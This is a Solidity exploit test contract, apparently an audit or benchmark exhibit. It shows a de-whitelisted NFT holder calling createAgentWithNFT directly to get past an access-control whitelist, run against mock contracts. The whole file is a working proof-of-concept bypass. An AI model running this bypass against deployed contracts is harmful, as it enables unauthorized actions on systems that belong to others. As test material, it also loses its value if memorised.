// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_485_L04_r1 is ExhibitHarness {
    MockERC721 nft;
    address attacker;
    bytes32 constant PID = keccak256("whitelist_bypass_project");
    string constant PROPOSAL = "base64Proposal";
    string constant URL = "https://example.com";

    function exploit() internal override {
        _impact("token_decimals", 18);

        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));

        attacker = vm.addr(0xA11CE);
        _attacker(attacker);
        nft.mint(attacker, 1);

        // Admin whitelists then removes the attacker, leaving them non-whitelisted.
        blueprint.addWhitelistAddress(attacker);
        blueprint.deleteWhitelistAddress(attacker);
        assertFalse(blueprint.isWhitelistUser(attacker), "attacker still whitelisted");

        // Non-whitelisted NFT holder calls the NFT path directly.
        bytes memory data = abi.encodeWithSignature(
            "createAgentWithNFT(bytes32,string,address,string,uint256)",
            PID,
            PROPOSAL,
            address(0),
            URL,
            uint256(1)
        );

        vm.prank(attacker);
        bool ok = _bypass("nonWhitelistedCreatesAgent", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        assertTrue(blueprint.getLatestDeploymentRequestID(attacker) != bytes32(0), "no deployment request");
        assertEq(uint256(blueprint.nftTokenIdMap(1)), 2, "NFT not marked Pickup");
    }
}
